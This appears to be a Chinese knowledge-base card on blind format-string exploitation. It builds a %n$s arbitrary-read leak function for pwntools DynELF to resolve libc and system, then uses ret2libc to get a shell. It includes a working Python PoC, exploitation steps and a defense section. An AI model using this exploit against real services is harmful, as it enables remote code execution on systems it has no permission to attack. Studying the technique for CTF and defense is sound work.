---
id: binary-pwn-format-string-blind-dynelf-no-dump-libc-resolve
title: 盲打格式化字符串免 dump：%n$s 构造 leak(addr) 喂给 DynELF 动态解析 libc 与 system
type: scenario
domain: binary
path: binary/pwn/format-string
technique: blind-format-string-dynelf-leak-resolve
tags:
- pwn
- format-string
- blind
- dynelf
- libc
- leak
- ret2libc
- x86
- pwntools
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:30:01+08:00'
  notes: 已对照原文全文核对：参数槽 leak 函数、DynELF 基址 0x8048000、GOT 偏移 0xd4350 与原文脚本一致；原文4张图片为外链图床且未随文落盘，图片内容无法核对；无其他未验证点
url: /docs/binary/pwn/format-string/binary-pwn-format-string-blind-dynelf-no-dump-libc-resolve/
draft: false
kb_aliases:
- DynELF 盲打
- 免 dump 泄露 libc
- 格式化字符串 DynELF
- blind pwn DynELF
- 循环泄露内存
- leak 函数解析 libc
---

## 一句话结论

在拿不到二进制/源码的盲打场景，若格式化字符串漏洞可反复触发且连接不断开、地址稳定，可把 `%n$s` 与目标地址组合成 `leak(addr)` 任意读原语，交给 pwntools 的 DynELF 从远端进程内存里的 ELF 程序头/动态段解析 libc 基址与 `system` 等导出符号，无需 dump 整个二进制即可 ret2libc；如果连接会断开或地址每次变化，则应改走 dump 二进制路线。

## 原理

- **格式化字符串任意读**：`%16$s` 把第 16 个参数位置的值当作 `char *` 输出其指向的字符串。把目标地址放到第 16 个参数槽即可读该地址：构造 `'%16$s#\n\0'.ljust(0x21, '\0') + p32(addr)`，格式串在前、按参数槽对齐填充、地址作为数据追加在后。`%s` 遇到 NUL 停止，所以 leak 函数按“已读长度”推进地址，每段后补一个 `\0`，循环到凑满 4 字节，保证任意地址都能读出定长数据。
- **DynELF 的工作方式**：pwntools 的 `DynELF(leak, base)` 只依赖调用者提供的任意读函数，从给定基址（No PIE 常见 `0x8048000`）读取 ELF 头与程序头，找到 `PT_DYNAMIC`，解析动态段的字符串表/符号表/`DT_NEEDED` 与 GOT，先定位所依赖 libc 的基址，再按名字解析导出符号；`libc.lookup('system', 'libc')` 即返回 system 的真实地址。整个过程不需要本地二进制，也不需要把内存 dump 下来。
- **替代做法**：也可以只泄露一个已知 GOT 项（如某函数 GOT），减去该 libc 中对应符号的偏移得到 libc 基址（原文用 `leak(0x804a010) - 0xd4350`），再用已知偏移算 system；DynELF 的好处是不依赖已知 libc 版本库。
- **成立前提**：leak 原语可循环触发（程序读入格式化字符串后能回到下一次读入，如菜单/循环 `read`），连接全程不断开且进程地址不变；目标主 ELF 基址已知（No PIE）或可从泄露指针推导。
- **局限**：真实盲打中服务常崩溃重连、地址变化（或 Web 框架复用地址），DynELF 的成百上千次读取无法维持，此时通用路线是先用 `%s` 把二进制逐段 dump 到本地再分析。

## 触发条件

- 存在 `printf(user_input)` 类格式化字符串漏洞，且能反复输入、连接保持。
- `%n$s` 可用（未被过滤），栈上有稳定的参数槽可放目标地址。
- 目标进程地址稳定（无 ASLR 或 fork 后地址不变），主 ELF 基址已知或可推导。
- 后续存在栈溢出/可写 GOT 等把控制流接到 `system` 的出口。

## 利用步骤

1. 枚举 `%1$p`…`%100$p`，找出格式化字符串自身占用的参数序号（原文 `%16$s`）以及栈上的 ELF/libc 指针。
2. 实现 `leak(addr)`：发送“格式串 + 对齐填充 + 目标地址”，接收 `%s` 输出；遇 NUL 截断时按已读长度推进地址、补 `\0` 继续，直到拿到所需字节数。
3. `DynELF(leak, 0x8048000)` 初始化，`libc.lookup('system', 'libc')` 得到 system；或泄露 GOT 项减已知偏移算 libc 基址。
4. 结合栈溢出构造 ret2libc（32 位 cdecl：`system` + 返回地址 + `/bin/sh`），或写 GOT 后触发调用。
5. 若 DynELF 因连接中断/地址漂移不可用，回退到逐段 dump 二进制再本地分析。

## PoC

```python
from pwn import *

def leak(addr):
    result = b''
    while len(result) < 4:
        # %16$s 读取第 16 参数槽指向的字符串；地址放在 0x21 对齐后的数据区
        payload = b'%16$s#\n\x00'.ljust(0x21, b'\x00') + p32(addr + len(result)) + b'\x00'
        sh.sendafter(b'Please tell me:', payload)
        sh.recvuntil(b'Repeater:')
        result += sh.recvuntil(b'#\n', drop=True) + b'\x00'   # %s 遇 NUL 停止，补回 NUL 推进
    log.info(hex(addr) + ' => ' + hex(u32(result[:4])))
    return result[:4]

libc = DynELF(leak, 0x8048000)                 # 主 ELF 基址（No PIE）
libc_addr = u32(leak(0x804a010)) - 0xd4350     # 或直接由 GOT 项算 libc 基址
system_addr = libc.lookup('system', 'libc')    # 动态解析 system
log.success('system: ' + hex(system_addr))
```

说明：偏移 `%16$s`、填充长度 `0x21`、GOT 地址与 libc 偏移均按原文环境记录，换目标需重新枚举；未在本机复跑。

## 变体与关联

- 与 dump 路线对比：[[ctf-pwn-blind-format-string-dump-binary-got-hijack]] 用 `%n$s` 把 ELF 逐段读回本地、再分析后门/GOT；本卡不落盘，直接在线解析符号，适合连接稳定且只需 libc 地址的场景。
- 64 位目标的地址后置与对齐写法见 [[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]。
- leak 原语可替换：`%p` 逐字读取、`write` 输出、未初始化栈回显等，只要能提供 `leak(addr)`，DynELF 都可工作。
- 边界：`%s` 被过滤、参数槽无法放置地址、连接断开/地址漂移、目标非 ELF 或静态链接（无动态段）时 DynELF 不成立。

## 检测与防御

- 修复：禁止用户输入直接作为格式串（`printf("%s", buf)`），编译加 `-Wformat-security -D_FORTIFY_SOURCE=2`。
- 加固：Full RELRO、PIE、ASLR，并让服务崩溃后以新 exec 重启（重新随机化地址），使 DynELF 无法维持稳定读取。
- 检测：同一连接高频出现 `%<n>$s`、`%<n>$p` 探测与成百上千次内存读取；请求速率与模式异常；进程内存被远程逐字节读取的流量特征。
